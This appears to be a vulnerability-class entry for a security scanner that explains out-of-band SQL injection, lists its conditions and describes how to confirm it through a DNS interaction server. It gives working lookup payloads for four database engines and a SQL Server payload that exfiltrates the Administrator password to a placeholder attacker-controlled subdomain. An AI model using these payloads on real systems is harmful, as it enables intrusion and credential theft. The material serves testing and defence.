---
family: sql_injection
title: Out-of-band (OAST) SQL injection
sources:
  - https://portswigger.net/web-security/sql-injection/blind
  - https://portswigger.net/web-security/sql-injection/cheat-sheet
---

## Mechanism

Some applications run the affected query asynchronously, in another thread, so the
response depends neither on the query result, nor on an error, nor on how long the query
takes. The injection is then shown through a second channel: the attacker makes the
database server perform a network interaction, usually a DNS lookup, to a domain they
control. DNS is chosen because production networks commonly let it out. Data can be put
into the looked-up host name, so the same interaction also exfiltrates it. Fix:
parameterised queries; restricting outbound traffic from the database server limits the
channel but not the flaw.

## Trigger conditions

The query is asynchronous and the database host can resolve external names. Nothing in
the HTTP exchange changes: quotes, conditions and sleep payloads all return the same
page in the same time. Typical lookup payloads are exec master..xp_dirtree
'//SUBDOMAIN/a' on Microsoft SQL Server, copy (SELECT '') to program 'nslookup
SUBDOMAIN' on PostgreSQL, LOAD_FILE('\\\\SUBDOMAIN\\a') on MySQL for Windows, and on
Oracle an XXE inside EXTRACTVALUE(xmltype(...)) or UTL_INADDR.get_host_address
('SUBDOMAIN'). A passive analyzer sees only the payload shape, and a probe without a
listener cannot confirm anything: this class needs an interaction server such as Burp
Collaborator.

## Confirmation

Generate a unique subdomain for each test, inject the lookup payload, then poll the
interaction server for a DNS or HTTP request naming that subdomain. An interaction that
arrives only after the payload was sent, and names its unique label, confirms the
injection. To exfiltrate, concatenate a subquery into the host name, for example on SQL
Server declare @p varchar(1024);set @p=(SELECT password FROM users WHERE
username='Administrator');exec('master..xp_dirtree "//'+@p+'.SUBDOMAIN/a"'). Without a
listener, record the input as untested for this class instead of reporting it clean.
